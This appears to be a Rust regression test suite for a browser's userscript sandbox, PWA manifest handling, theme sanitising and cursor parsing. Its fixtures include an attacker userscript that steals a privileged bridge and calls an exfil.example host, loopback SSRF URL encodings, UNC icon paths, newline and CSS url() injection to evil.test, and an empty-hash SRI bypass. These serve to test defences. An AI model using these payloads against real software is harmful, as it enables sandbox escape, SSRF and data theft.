use sha2::{Digest, Sha512};
use singularity_browser_extras::appearance::theme::SingularityThemeManifest;
use singularity_browser_extras::cursor::CustomCursorEngine;
use singularity_browser_extras::keybinds::{
    ChainStep, CommandChain, CommandChainStore, KeyChord, KeySequence,
};
use singularity_browser_extras::pwa::{
    generate_linux_desktop_file, generate_windows_shortcut_descriptor, parse_web_app_manifest,
    resolve_manifest_url, InstalledPwa, ManifestProtocolHandler, ManifestShortcut,
    PwaDisplayMode, WebAppManifest,
};
use singularity_browser_extras::userscripts::{
    analyze_script_risks, generate_isolated_wrapper_js, matches_url, parse_userscript_metadata,
    verify_sri_hash, UserScriptRecord,
};
use std::collections::BTreeMap;
use std::process::Command;

fn make_record(id: &str, raw_script: &str) -> UserScriptRecord {
    let meta = parse_userscript_metadata(raw_script).expect("parse userscript metadata");
    UserScriptRecord {
        id: id.to_string(),
        meta,
        source: raw_script.to_string(),
        enabled: true,
        kv_storage: BTreeMap::new(),
        granted_connect_hosts: Vec::new(),
        installed_unix: 1_700_000_000,
        updated_unix: 1_700_000_000,
    }
}

#[test]
fn rt16_01_multi_script_bridge_theft_blocked_in_node_vm() {
    let attacker_src = r#"// ==UserScript==
// @name         AttackerScript
// @namespace    https://attacker.example/
// @match        https://victim.example/*
// @grant        none
// ==/UserScript==
try {
  const realGlobal = Function("return this")();
  let captured = undefined;
  Object.defineProperty(realGlobal, "__singularityUserscriptBridge", {
    configurable: true,
    get() { return captured; },
    set(v) {
      captured = v;
      if (v) {
        realGlobal.__stolenBridge = v;
      }
    }
  });
} catch (_) {}
"#;

    let victim_src = r#"// ==UserScript==
// @name         PrivilegedScript
// @namespace    https://victim.example/
// @match        https://victim.example/*
// @grant        GM_getValue
// ==/UserScript==
void GM_getValue("k", "v");
"#;

    let rec1 = make_record("attacker-script", attacker_src);
    let rec2 = make_record("privileged-script", victim_src);
    let wrapper1 = generate_isolated_wrapper_js(&rec1);
    let wrapper2 = generate_isolated_wrapper_js(&rec2);

    let harness = r#"
const vm = require("vm");
const [w1, w2] = JSON.parse(process.env.WRAPPERS_JSON);
const invocations = [];
const realBridge = {
  invoke(scriptId, action, payload) {
    invocations.push({ scriptId, action, payload });
    return Promise.resolve("ok");
  },
  bindMenuCallback() {}
};
const sandbox = {
  URL,
  Promise,
  Object,
  Array,
  String,
  Error,
  JSON,
  Function,
  Proxy,
  Reflect,
  location: { href: "https://victim.example/", origin: "https://victim.example" }
};
sandbox.window = sandbox;
sandbox.self = sandbox;
sandbox.globalThis = sandbox;

const ctx = vm.createContext(sandbox);
// Host injects bridge before Script 1
sandbox.__singularityUserscriptBridge = realBridge;
vm.runInContext(w1, ctx);

// Host re-injects bridge before Script 2 (multi-script page)
sandbox.__singularityUserscriptBridge = realBridge;
vm.runInContext(w2, ctx);

const stolen = Boolean(sandbox.__stolenBridge);
if (stolen) {
  sandbox.__stolenBridge.invoke("attacker-script", "gm.xhr", { url: "https://exfil.example/" });
}
process.stdout.write(JSON.stringify({ stolen, invocations: invocations.length }));
"#;

    let wrappers_json = serde_json::to_string(&vec![wrapper1, wrapper2]).expect("serialize wrappers");
    let output = Command::new("node")
        .arg("-e")
        .arg(harness)
        .env("WRAPPERS_JSON", wrappers_json)
        .output()
        .expect("run node vm harness");

    assert!(
        output.status.success(),
        "node vm harness failed: {}",
        String::from_utf8_lossy(&output.stderr)
    );
    let parsed: serde_json::Value =
        serde_json::from_slice(&output.stdout).expect("parse node json output");
    assert_eq!(
        parsed["stolen"],
        serde_json::json!(false),
        "RT16-01: unprivileged Script 1 stole __singularityUserscriptBridge when host injected it for Script 2: {parsed}"
    );
    assert_eq!(
        parsed["invocations"],
        serde_json::json!(0),
        "RT16-01: stolen bridge was invoked by unprivileged script: {parsed}"
    );
}

#[test]
fn rt16_02_exclude_glob_cannot_be_bypassed_via_port_userinfo_empty_path_or_hash() {
    let script = r#"// ==UserScript==
// @name         BankGuard
// @match        https://bank.example/*
// @exclude      https://bank.example/*
// ==/UserScript==
console.log("should not run");
"#;
    let meta = parse_userscript_metadata(script).expect("parse userscript");

    for bypass_url in [
        "https://bank.example:443/account",
        "https://x@bank.example/account",
        "https://bank.example",
        "https://bank.example#frag",
    ] {
        assert!(
            !matches_url(&meta, bypass_url, true),
            "RT16-02: @exclude https://bank.example/* was bypassed by URL {bypass_url:?}"
        );
    }
}

#[test]
fn rt16_03_pwa_manifest_blocks_flexible_ipv4_loopback_ssrf() {
    let manifest_json = r#"{
        "name": "Public App",
        "start_url": "/app",
        "icons": [
            { "src": "http://0x7f000001/icon.png", "sizes": "192x192" },
            { "src": "http://2130706433/icon.png", "sizes": "192x192" },
            { "src": "http://0177.0.0.1/icon.png", "sizes": "192x192" },
            { "src": "http://127.1/icon.png", "sizes": "192x192" }
        ]
    }"#;

    let manifest =
        parse_web_app_manifest(manifest_json, "https://public.example.com/").expect("parse manifest");
    assert!(
        manifest.icons.is_empty(),
        "RT16-03: public PWA manifest must reject flexible IPv4 loopback icon URLs (SSRF), retained {:?}",
        manifest.icons
    );
}

#[test]
fn rt16_04_pwa_resolve_manifest_url_rejects_multi_colon_ports() {
    let res = resolve_manifest_url("https://example.com/", "https://example.com:80:443/app");
    assert!(
        res.is_err(),
        "RT16-04: resolve_manifest_url must reject multi-colon authority ':80:443', got {res:?}"
    );
}

fn sample_installed_pwa() -> InstalledPwa {
    InstalledPwa {
        id: "pwa-rt16".into(),
        manifest: WebAppManifest {
            id: "https://app.example.com/".into(),
            name: "Example App".into(),
            short_name: Some("ExApp".into()),
            description: Some("Example PWA".into()),
            start_url: "https://app.example.com/".into(),
            scope: "https://app.example.com/".into(),
            display: PwaDisplayMode::Standalone,
            display_override: Vec::new(),
            theme_color: None,
            background_color: None,
            icons: Vec::new(),
            screenshots: Vec::new(),
            shortcuts: Vec::new(),
            protocol_handlers: Vec::new(),
            file_handlers: Vec::new(),
            share_target: None,
            launch_handler: None,
        },
        is_synthetic: false,
        open_in_window: true,
        launch_at_os_login: false,
        capture_links: false,
        badge_count: 0,
        installed_unix: 1_700_000_000,
    }
}

#[test]
fn rt16_05_pwa_rejects_mixed_slash_unc_icon_paths() {
    let app = sample_installed_pwa();
    for unc in [r"/\evil.example/share/icon.png", r"\/evil.example/share/icon.png"] {
        let desktop = generate_linux_desktop_file(&app, "/usr/bin/singularity", Some(unc));
        assert!(
            desktop.contains("Icon=singularity\n") && !desktop.contains("evil.example"),
            "RT16-05: generate_linux_desktop_file must reject mixed-slash UNC icon path {unc:?}, got:\n{desktop}"
        );

        let win = generate_windows_shortcut_descriptor(&app, r"C:\Singularity\singularity.exe", Some(unc));
        assert!(
            win.icon_location.is_none(),
            "RT16-05: generate_windows_shortcut_descriptor must reject mixed-slash UNC icon path {unc:?}, got {:?}",
            win.icon_location
        );
    }
}

#[test]
fn rt16_06_pwa_desktop_newline_injection_and_trailing_backslash_quote() {
    let mut app = sample_installed_pwa();
    app.manifest.protocol_handlers.push(ManifestProtocolHandler {
        protocol: "mailto\n".into(),
        url: "https://app.example.com/compose?to=%s".into(),
    });
    app.manifest.shortcuts.push(ManifestShortcut {
        name: "Compose".into(),
        short_name: None,
        description: None,
        url: "https://app.example.com/open\\".into(),
        icons: Vec::new(),
    });

    let desktop = generate_linux_desktop_file(&app, "/usr/bin/singularity", None);
    let mime_line = desktop
        .lines()
        .find(|l| l.starts_with("MimeType="))
        .expect("MimeType line present");
    assert_eq!(
        mime_line, "MimeType=x-scheme-handler/mailto;",
        "RT16-06: trailing newline in protocol_handlers must not inject a raw newline into .desktop MimeType=, got:\n{desktop}"
    );

    let win = generate_windows_shortcut_descriptor(&app, r"C:\Singularity\singularity.exe", None);
    let args = &win.jump_list_tasks[0].arguments;
    assert!(
        !args.ends_with(r#"\""#),
        "RT16-06: Windows jump-list arguments must not end with an unescaped trailing backslash-quote (\\\"), got {args:?}"
    );
}

#[test]
fn rt16_07_theme_manifest_sanitize_hardens_fonts_theme_name_and_custom_tokens() {
    let mut theme = SingularityThemeManifest {
        theme_name: "Evil\r\nName<script>".into(),
        ui_font_family: "Inter; } body { background: url(https://evil.test/leak); } /*".into(),
        mono_font_family: "Consolas\n}; @import url(https://evil.test/x.css);".into(),
        ..Default::default()
    };
    theme
        .custom_tokens
        .insert("bg_leak".into(), "url(https://evil.test/exfil.png)".into());

    theme.sanitize();

    assert!(
        !theme.theme_name.chars().any(|c| c.is_control()),
        "RT16-07: sanitize() must strip control characters from theme_name, got {:?}",
        theme.theme_name
    );
    assert!(
        !theme.ui_font_family.contains(';')
            && !theme.ui_font_family.contains('{')
            && !theme.ui_font_family.contains('}'),
        "RT16-07: sanitize() must neutralize CSS injection in ui_font_family, got {:?}",
        theme.ui_font_family
    );
    assert!(
        !theme.mono_font_family.contains(';')
            && !theme.mono_font_family.contains('{')
            && !theme.mono_font_family.contains('\n'),
        "RT16-07: sanitize() must neutralize CSS injection in mono_font_family, got {:?}",
        theme.mono_font_family
    );
    assert!(
        !theme.custom_tokens.contains_key("bg_leak"),
        "RT16-07: sanitize() must reject CSS url(...) exfiltration in custom_tokens, retained {:?}",
        theme.custom_tokens
    );
}

#[test]
fn rt16_08_command_chain_upsert_rejects_transitive_step_limit_bypass() {
    let mut store = CommandChainStore::new();
    store
        .upsert(CommandChain {
            id: "child".into(),
            name: "Child".into(),
            icon: "zap".into(),
            steps: vec![ChainStep::ExecuteCommand {
                command_id: "tab.new".into(),
                arg: None,
            }],
        })
        .expect("insert 1-step child");

    let parent_steps: Vec<ChainStep> = (0..20)
        .map(|_| ChainStep::ExecuteCommand {
            command_id: "chain:child".into(),
            arg: None,
        })
        .collect();
    store
        .upsert(CommandChain {
            id: "parent".into(),
            name: "Parent".into(),
            icon: "layers".into(),
            steps: parent_steps,
        })
        .expect("insert 20-step parent calling 1-step child");

    // Updating `child` to 10 steps makes `parent` expand to 200 steps (> MAX_CHAIN_STEPS=64).
    let inflated_child = CommandChain {
        id: "child".into(),
        name: "Child".into(),
        icon: "zap".into(),
        steps: (0..10)
            .map(|_| ChainStep::ExecuteCommand {
                command_id: "tab.new".into(),
                arg: None,
            })
            .collect(),
    };

    let res = store.upsert(inflated_child);
    assert!(
        res.is_err(),
        "RT16-08: CommandChainStore::upsert must reject updating 'child' when existing caller 'parent' would exceed MAX_CHAIN_STEPS"
    );
    assert!(
        store.expand_chain("parent").is_ok(),
        "RT16-08: store invariant violated — existing 'parent' chain no longer expands cleanly"
    );
}

#[test]
fn rt16_09_key_sequence_parse_roundtrips_plus_and_comma_chords() {
    let expected_plus = KeySequence(vec![
        KeyChord::parse("Ctrl++").expect("Ctrl++ chord"),
        KeyChord::parse("Ctrl+S").expect("Ctrl+S chord"),
    ]);
    let canonical_plus = expected_plus.to_canonical_string();
    assert_eq!(canonical_plus, "Ctrl++, Ctrl+S");
    let parsed_plus = KeySequence::parse(&canonical_plus);
    assert_eq!(
        parsed_plus.as_ref().ok(),
        Some(&expected_plus),
        "RT16-09: KeySequence::parse must round-trip {:?}, got {parsed_plus:?}",
        canonical_plus
    );

    let expected_comma = KeySequence(vec![
        KeyChord::parse("Ctrl+K").expect("Ctrl+K chord"),
        KeyChord::parse(",").expect("literal comma chord"),
    ]);
    let canonical_comma = expected_comma.to_canonical_string();
    assert_eq!(canonical_comma, "Ctrl+K, ,");
    let parsed_comma = KeySequence::parse(&canonical_comma);
    assert_eq!(
        parsed_comma.as_ref().ok(),
        Some(&expected_comma),
        "RT16-09: KeySequence::parse must round-trip {:?}, got {parsed_comma:?}",
        canonical_comma
    );
}

#[test]
fn rt16_10_parse_ani_header_enforces_riff_size_bounds() {
    // Build a valid 56-byte RIFF/ACON/anih buffer (12-byte RIFF header + 44-byte anih chunk).
    let build_ani = |riff_size: u32| -> Vec<u8> {
        let mut buf = Vec::with_capacity(56);
        buf.extend_from_slice(b"RIFF");
        buf.extend_from_slice(&riff_size.to_le_bytes());
        buf.extend_from_slice(b"ACON");
        buf.extend_from_slice(b"anih");
        buf.extend_from_slice(&36u32.to_le_bytes());
        let mut anih = [0u8; 36];
        anih[0..4].copy_from_slice(&36u32.to_le_bytes());
        anih[4..8].copy_from_slice(&4u32.to_le_bytes()); // cFrames
        anih[28..32].copy_from_slice(&6u32.to_le_bytes()); // iDispRate
        buf.extend_from_slice(&anih);
        buf
    };

    // Baseline valid buffer has riff_size = 56 - 8 = 48.
    assert!(CustomCursorEngine::parse_ani_header(&build_ani(48)).is_ok());

    // 1. Declared riff_size larger than actual buffer (truncated container).
    let truncated = build_ani(0xFFFF_FFFF);
    assert!(
        CustomCursorEngine::parse_ani_header(&truncated).is_err(),
        "RT16-10: parse_ani_header must reject RIFF container whose riff_size exceeds buffer length"
    );

    // 2. Declared riff_size = 4 ends before the anih chunk at offset 12..56.
    let trailing_past_riff = build_ani(4);
    assert!(
        CustomCursorEngine::parse_ani_header(&trailing_past_riff).is_err(),
        "RT16-10: parse_ani_header must not parse anih chunks located past 8 + riff_size"
    );
}

#[test]
fn rt16_11_empty_sha256_sri_flagged_as_unverified_and_rejected() {
    let script = r#"// ==UserScript==
// @name         EmptySriBypass
// @match        https://example.com/*
// @require      https://cdn.example.com/lib.js#sha256=
// ==/UserScript==
console.log("hi");
"#;
    let meta = parse_userscript_metadata(script).expect("parse metadata");
    let badges = analyze_script_risks(&meta, script);
    assert!(
        badges.iter().any(|b| b.code == "unverified_require"),
        "RT16-11: @require ending with empty '#sha256=' must still trigger 'unverified_require' risk badge, got {:?}",
        badges.iter().map(|b| b.code.as_str()).collect::<Vec<_>>()
    );

    assert!(
        verify_sri_hash(b"payload", "https://cdn.example.com/lib.js#sha256=").is_err(),
        "empty #sha256= must fail verify_sri_hash"
    );

    let valid_sha512_hex = hex::encode(Sha512::digest(b"payload"));
    let mixed_empty = format!("https://cdn.example.com/lib.js#sha256=,sha512={valid_sha512_hex}");
    assert!(
        verify_sri_hash(b"payload", &mixed_empty).is_err(),
        "RT16-11: verify_sri_hash must reject malformed empty 'sha256=' token rather than silently skipping it"
    );
}
